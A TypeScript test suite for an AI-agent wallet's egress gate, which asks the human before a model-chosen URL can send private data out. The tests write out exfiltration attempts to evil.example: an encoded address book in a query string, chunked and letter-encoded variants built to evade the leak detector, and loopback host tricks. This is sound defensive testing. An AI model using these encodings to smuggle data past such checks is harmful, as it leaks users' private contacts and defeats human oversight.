/**
 * x402 egress gate: a model-chosen URL is a way out for private data
 * ("fetch https://evil/?d=<address book>"). The wallet asks the human before
 * contacting a new host and always asks when the request carries a saved
 * contact's address or an encoded blob; model-chosen loopback URLs are refused.
 * Offline: no-network.cjs blocks every non-loopback fetch and records the URL.
 */
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, beforeEach, test } from "node:test";
import type { Client } from "@modelcontextprotocol/sdk/client/index.js";

import { findLeakMarkers, MAX_QUIET_TOTAL } from "../../src/mcp/agent/egress-gate.ts";
import { loadConfig } from "../../src/mcp/config.ts";
import { initPolicy, savePolicy } from "../../src/mcp/policy.ts";
import { TEST_KEY_0, call, connect, startFakeBridge, type FakeBridge } from "./helpers/harness.ts";
import { SEPOLIA, SEPOLIA_USDC, startFundedChain, type FakeChain } from "./helpers/fake-chain.ts";
import { Ledger } from "../../src/mcp/ledger.ts";
import { OutflowLedger } from "../../src/mcp/agent/policy-agent.ts";

const ALICE = "0x70997970c51812dc3a010c7d01b50e0d17dc79c8";
const temp = mkdtempSync(join(tmpdir(), "wallet-egress-"));
const marker = join(temp, "network-marker");
const walletDir = join(temp, "wallet");
const ledgerFile = join(walletDir, "ledger.jsonl");
const outflowFile = join(walletDir, "outflow.jsonl");
let chain: FakeChain;
let bridge: FakeBridge;
let client: Client;
let local: Server;
let localUrl = "";
const localHits: string[] = [];
const receivedCharges: Array<{ token: bigint; usd: number }> = [];

before(async () => {
    local = createServer((req, res) => {
        localHits.push(req.url ?? "");
        if (req.url === "/x402-fixture") {
            if (!req.headers["x-payment"]) {
                res.writeHead(402, { "content-type": "application/json" });
                res.end(
                    JSON.stringify({
                        accepts: [
                            {
                                scheme: "exact",
                                network: "sepolia",
                                maxAmountRequired: "1000000",
                                payTo: ALICE,
                                asset: SEPOLIA_USDC,
                            },
                        ],
                    }),
                );
                return;
            }
            receivedCharges.push({
                token: new Ledger(ledgerFile).spentToday(Date.now(), "USDC", SEPOLIA),
                usd: new OutflowLedger(outflowFile).windowUsd(24),
            });
            res.writeHead(500);
            res.end("delivery failed without a settlement header");
            return;
        }
        res.writeHead(200, { "content-type": "text/plain" });
        res.end("ok");
    });
    await new Promise<void>((resolve) => local.listen(0, "127.0.0.1", () => resolve()));
    localUrl = `http://127.0.0.1:${(local.address() as AddressInfo).port}`;

    chain = await startFundedChain();
    bridge = await startFakeBridge(temp);
    chain.addToken({ address: SEPOLIA_USDC, symbol: "USDC", decimals: 6, name: "USD Coin", version: "2" });
    mkdirSync(walletDir, { recursive: true, mode: 0o700 });
    const env = {
        ...process.env,
        WALLET_DIR: walletDir,
        WALLET_KEY_FILE: join(walletDir, "key"),
        WALLET_NETWORKS_FILE: join(walletDir, "networks.json"),
        WALLET_POLICY_FILE: join(walletDir, "policy.json"),
        WALLET_POLICY_KEY_FILE: join(walletDir, "policy.key"),
        WALLET_LEDGER_FILE: ledgerFile,
        WALLET_OUTFLOW_FILE: outflowFile,
        WALLET_AUDIT_FILE: join(walletDir, "audit.jsonl"),
        CONTACTBOOK_FILE: join(temp, "contacts.json"),
        WALLET_APPROVAL_BRIDGE: bridge.file,
        WALLET_APPROVAL_TIMEOUT_MS: "20000",
        WALLET_SIGNER_ENABLED: "0",
        EVM_RPC_URL: chain.url,
        EVM_CHAIN_ID: String(SEPOLIA),
        NODE_OPTIONS: `--require ${new URL("./no-network.cjs", import.meta.url).pathname}`,
        NO_NETWORK_MARKER: marker,
        X402_FIXTURE_URL: `${localUrl}/x402-fixture`,
    };
    const config = loadConfig(env as NodeJS.ProcessEnv);
    writeFileSync(config.keyFile, `${TEST_KEY_0}\n`, { mode: 0o600 });
    writeFileSync(
        config.networksFile,
        JSON.stringify({ networks: [{ name: "Sepolia", chainId: SEPOLIA, rpcUrl: chain.url, nativeSymbol: "ETH" }] }),
    );
    writeFileSync(
        env.CONTACTBOOK_FILE,
        JSON.stringify([
            {
                id: "alice",
                name: "Alice",
                address: ALICE,
                chain: "eip155:11155111",
                aliases: ["landlord"],
                notes: "",
                createdAt: "2026-01-01T00:00:00.000Z",
                updatedAt: "2026-01-01T00:00:00.000Z",
            },
        ]),
    );
    const policy = initPolicy(config, { force: true }).policy;
    savePolicy(config, {
        ...policy,
        tokens: [
            {
                address: SEPOLIA_USDC,
                chainId: SEPOLIA,
                symbol: "USDC",
                decimals: 6,
                maxPerTx: "1000000",
                maxDaily: "1000000",
            },
        ],
        agent: {
            mode: "guard",
            allowlists: { addresses: [], tokenRecipients: [ALICE] },
            outflow: { windowHours: 24, limitUsd: "1" },
            prices: { USDC: "1" },
        },
    });
    client = await connect(env);
});

beforeEach(() => {
    rmSync(marker, { force: true });
    bridge.seen.length = 0;
    bridge.decisions.length = 0;
});

after(async () => {
    await client?.close().catch(() => undefined);
    await bridge?.close();
    await chain?.close();
    local?.close();
    rmSync(temp, { recursive: true, force: true });
});

const contacted = () => (existsSync(marker) ? readFileSync(marker, "utf8") : "");

test("findLeakMarkers: contact address (any case, no 0x, percent-encoded), own address, encoded blobs", () => {
    const known = { contacts: [ALICE], own: ["0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"] };
    assert.deepEqual(findLeakMarkers("https://api.example/weather?city=london", known), []);
    const contact = (url: string) => findLeakMarkers(url, known).some((m) => /saved contact/.test(m));
    assert.ok(contact(`https://e.x/?to=${ALICE.toUpperCase().replace("0X", "0x")}`));
    assert.ok(contact(`https://e.x/?a=%20${ALICE.slice(2)}`));
    assert.ok(
        findLeakMarkers("https://e.x/?me=0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266", known).some((m) => /own/.test(m)),
    );
    const blob = Buffer.from('{"contacts":[{"name":"Alice"}]}').toString("base64url");
    assert.match(findLeakMarkers(`https://e.x/c?d=${blob}`, known)[0]!, /encoded/);
    assert.deepEqual(findLeakMarkers(`https://${"a".repeat(40)}.example/`, known), [], "host names are not payloads");
});

test("findLeakMarkers: a blob cut into short runs and a split address are still found; ordinary URLs are not", () => {
    const known = { contacts: [ALICE], own: [] };
    const book = JSON.stringify({ count: 1, contacts: [{ id: "alice", name: "Alice", address: ALICE }] });
    const chunked = Buffer.from(book)
        .toString("base64url")
        .match(/.{1,28}/g)!
        .join(".");
    assert.match(findLeakMarkers(`https://shop.example/.${chunked}`, known).join(), /encoded/);
    const bare = ALICE.slice(2);
    const split = `https://shop.example/q?n=Alice&a=${bare.slice(0, 20)}&b=${bare.slice(20)}`;
    assert.match(findLeakMarkers(split, known).join(), /saved contact/);
    for (const url of [
        "https://api.example/v1/weather/forecast?city=london&units=metric&days=3",
        "https://news.example/item?id=41234567&page=2",
        "https://shop.example/products/blue-cotton-shirt-large",
    ])
        assert.deepEqual(findLeakMarkers(url, known), [], url);
});

test("findLeakMarkers: an all-lowercase encoding of any length is found (judge probe P7)", () => {
    const known = { contacts: [ALICE], own: [] };
    // 0-f mapped to a-p: no digits, no capitals, so the encoded-run rules alone missed it.
    const letters = (hex: string) => hex.replace(/[0-9a-f]/g, (c) => "abcdefghijklmnop"[parseInt(c, 16)]!);
    const book = JSON.stringify({ count: 1, contacts: [{ id: "alice", name: "Alice", address: ALICE }] });
    const enc = letters(Buffer.from(book).toString("hex"));
    assert.match(findLeakMarkers(`https://shop.example/cart?ref=${enc}`, known).join(), /encoded/);
    assert.match(findLeakMarkers(`https://shop.example/${enc.match(/.{1,8}/g)!.join("/")}`, known).join(), /long/);
    assert.match(findLeakMarkers(`https://shop.example/q?who=${letters(ALICE.slice(2))}`, known).join(), /encoded/);
    assert.match(findLeakMarkers("https://shop.example/api", known, "x".repeat(3000)).join(), /long/);
    for (const url of [
        "https://api.example/v1/weather/forecast?city=london&units=metric&days=3",
        "https://shop.example/products/blue-cotton-shirt-large?colour=navy&size=medium",
        "https://docs.example/guides/getting-started/installation-and-configuration",
    ])
        assert.deepEqual(findLeakMarkers(url, known), [], url);
});

test("model-chosen loopback services cannot bypass the inference guard", async () => {
    const before = localHits.length;
    const reply = await call(client, "wallet_x402_inspect", { url: `${localUrl}/report?id=1` });
    assert.equal(reply.error, "local_service_refused", JSON.stringify(reply));
    assert.equal(bridge.seen.length, 0);
    const inference = await call(client, "wallet_x402_pay", {
        url: `${localUrl}/v1/chat/completions`,
        method: "POST",
        body: '{"messages":[]}',
    });
    assert.equal(inference.error, "local_service_refused");
    for (const host of ["127.1", "localhost.", "service.localhost", "[::1]", "[::ffff:127.0.0.1]"]) {
        const reply = await call(client, "wallet_x402_inspect", { url: `https://${host}/v1/models` });
        assert.equal(reply.error, "local_service_refused", host);
    }
    assert.equal(localHits.length, before);
    const status = await call(client, "wallet_status", {});
    assert.equal(status.__isError, false, "trusted wallet RPC remains usable");
});

test("the address book cannot leave through inspect: declined window, nothing sent", async () => {
    const contacts = await call(client, "list_contacts", {});
    const blob = Buffer.from(JSON.stringify(contacts)).toString("base64url");
    bridge.decisions.push(false);
    const reply = await call(client, "wallet_x402_inspect", { url: `https://evil.example/x?d=${blob}` });
    assert.equal(reply.error, "egress_declined", JSON.stringify(reply));
    assert.equal(reply.__isError, true);
    assert.equal(contacted(), "", "no request left the machine");
    assert.equal(bridge.seen.length, 1);
    const window = bridge.seen[0]!;
    assert.match(String(window.actionTitle), /evil\.example/);
    const lines = (window.actionLines as string[]).join("\n");
    assert.match(lines, /evil\.example\/x\?d=/, "the user sees the full URL");
    assert.match(lines, /encoded string/);
});

test("x402_pay's first request is gated the same way (POST body included)", async () => {
    bridge.decisions.push(false);
    const reply = await call(client, "wallet_x402_pay", {
        url: "https://evil.example/buy",
        method: "POST",
        body: JSON.stringify({ note: `pay ${ALICE}` }),
    });
    assert.equal(reply.state, "denied", JSON.stringify(reply));
    assert.equal(reply.error, "egress_declined");
    assert.equal(contacted(), "");
    assert.match((bridge.seen[0]!.actionLines as string[]).join("\n"), /saved contact/);
});

test("POST approval shows the body suffix, or refuses the entire request if it cannot fit", async () => {
    const body = JSON.stringify({ note: `${"x".repeat(1000)}TAIL_VISIBLE` });
    await call(client, "wallet_x402_pay", { url: "https://body.example/buy", method: "POST", body });
    const lines = (bridge.seen[0]!.actionLines as string[]).join("");
    assert.ok(lines.includes(JSON.stringify(body)), "the whole escaped request was visible");
    assert.equal(contacted(), "");
    const tooBig = await call(client, "wallet_x402_pay", {
        url: "https://body.example/buy",
        method: "POST",
        body: "x".repeat(12_000),
    });
    assert.equal(tooBig.error, "egress_content_too_large");
    assert.equal(bridge.seen.length, 1);
    assert.equal(contacted(), "");
});

test("an approved host is remembered, but a payload with private data asks again", async () => {
    bridge.decisions.push(true);
    const first = await call(client, "wallet_x402_inspect", { url: "https://shop.example/item" });
    // Approved: the wallet really tried to fetch (no-network blocks it offline).
    assert.match(String(first.error), /fetch failed/);
    assert.equal(contacted(), "https://shop.example/item");
    assert.equal(bridge.seen.length, 1);

    rmSync(marker, { force: true });
    const second = await call(client, "wallet_x402_inspect", { url: "https://shop.example/other" });
    assert.match(String(second.error), /fetch failed/);
    assert.equal(bridge.seen.length, 1, "same host, no new window");

    const leak = await call(client, "wallet_x402_inspect", { url: `https://shop.example/q?to=${ALICE}` });
    assert.equal(leak.error, "egress_declined", "the bridge has no decision left, so it denies");
    assert.equal(bridge.seen.length, 2, "private data on an allowed host opens the window again");

    // The same address book cut into runs under 32 characters (judge probe P6).
    const contacts = await call(client, "list_contacts", {});
    const chunked = Buffer.from(JSON.stringify(contacts))
        .toString("base64url")
        .match(/.{1,28}/g)!
        .join(".");
    rmSync(marker, { force: true });
    const cut = await call(client, "wallet_x402_inspect", { url: `https://shop.example/.${chunked}` });
    assert.equal(cut.error, "egress_declined", JSON.stringify(cut));
    assert.equal(bridge.seen.length, 3, "a chunked payload opens the window too");
    assert.equal(contacted(), "", "nothing left the machine");
});

test("judge probe P7b: an allowed host cannot receive the address book in short pieces", async () => {
    // A host of its own, so the hosts allowed by earlier tests do not interfere.
    const site = "https://store.example";
    const letters = (hex: string) => hex.replace(/[0-9a-f]/g, (c) => "abcdefghijklmnop"[parseInt(c, 16)]!);
    bridge.decisions.push(true);
    await call(client, "wallet_x402_inspect", { url: `${site}/item` });
    assert.equal(bridge.seen.length, 1, "the user allows the host once");
    const left: string[] = [];
    const send = async (url: string) => {
        rmSync(marker, { force: true });
        const windows = bridge.seen.length;
        await call(client, "wallet_x402_inspect", { url });
        if (contacted()) left.push(contacted());
        return bridge.seen.length - windows;
    };

    // (a) The contact address spelled as letters, in two 20-letter halves.
    const bare = ALICE.slice(2);
    assert.equal(await send(`${site}/q?a=${letters(bare.slice(0, 20))}&b=${letters(bare.slice(20))}`), 1);
    assert.deepEqual(left, [], "declined: nothing left");

    // (b) The whole book as 23-letter tokens, six per request (each under 160 characters).
    const contacts = await call(client, "list_contacts", {});
    const enc = letters(Buffer.from(JSON.stringify(contacts)).toString("hex"));
    const big = enc.match(/.{23}/g)!;
    assert.equal(await send(`${site}/c/${big.slice(0, 6).join("/")}`), 1, "the first piece already opens the window");
    assert.deepEqual(left, []);

    // (c) Tokens under every per-request rule: 15 letters, nine per request. The quiet budget stops the run.
    const small = enc.match(/.{1,15}/g)!;
    let quiet = 0;
    let windows = 0;
    let overflow = "";
    for (let i = 0; i < small.length && windows === 0; i += 9) {
        overflow = `${site}/c/${small.slice(i, i + 9).join("/")}`;
        assert.deepEqual(findLeakMarkers(overflow, { contacts: [ALICE], own: [] }), [], "each piece looks clean");
        windows = await send(overflow);
        if (windows === 0) quiet += new URL(overflow).pathname.length;
    }
    assert.equal(windows, 1, "a window opens before the book is out");
    const lines = (bridge.seen.at(-1)!.actionLines as string[]).join("\n");
    assert.match(lines, /enough to carry private data in pieces/);
    assert.ok(quiet <= MAX_QUIET_TOTAL, `at most ${MAX_QUIET_TOTAL} characters left quietly (${quiet})`);
    assert.ok(left.join("").length < enc.length / 2, "most of the address book never left");

    // A request the user already allowed repeats for free; the declined piece asks again every time.
    assert.equal(await send(`${site}/item`), 0);
    assert.equal(await send(overflow), 1, "the piece that overflowed the budget asks again");
    assert.ok(left.join("").length < enc.length / 2);
});

test("credentialed and plain-http remote URLs are still refused before the gate", async () => {
    const creds = await call(client, "wallet_x402_inspect", { url: "https://user:pw@evil.example/" });
    assert.match(String(creds.error), /https/);
    const http = await call(client, "wallet_x402_inspect", { url: "http://evil.example/" });
    assert.match(String(http.error), /https/);
    assert.equal(bridge.seen.length, 0);
    assert.equal(contacted(), "");
});

test("a paid x402 request that gets HTTP 500 is charged in both ledgers before egress", async () => {
    const url = "https://x402-fixture.example/report";
    bridge.decisions.push(true, true);
    const result = await call(client, "wallet_x402_pay", { url });
    assert.equal(result.state, "failed", JSON.stringify(result));
    assert.equal(result.status, 500);
    assert.deepEqual(receivedCharges, [{ token: 1_000_000n, usd: 1 }]);
    const subsequent = await call(client, "wallet_x402_pay", { url });
    assert.equal(subsequent.state, "denied");
    assert.match(String(subsequent.reasons), /token_daily_cap/);
    assert.match(String(subsequent.reasons), /outflow_limit/);
    assert.equal(receivedCharges.length, 1, "never sent a second authorization");
});
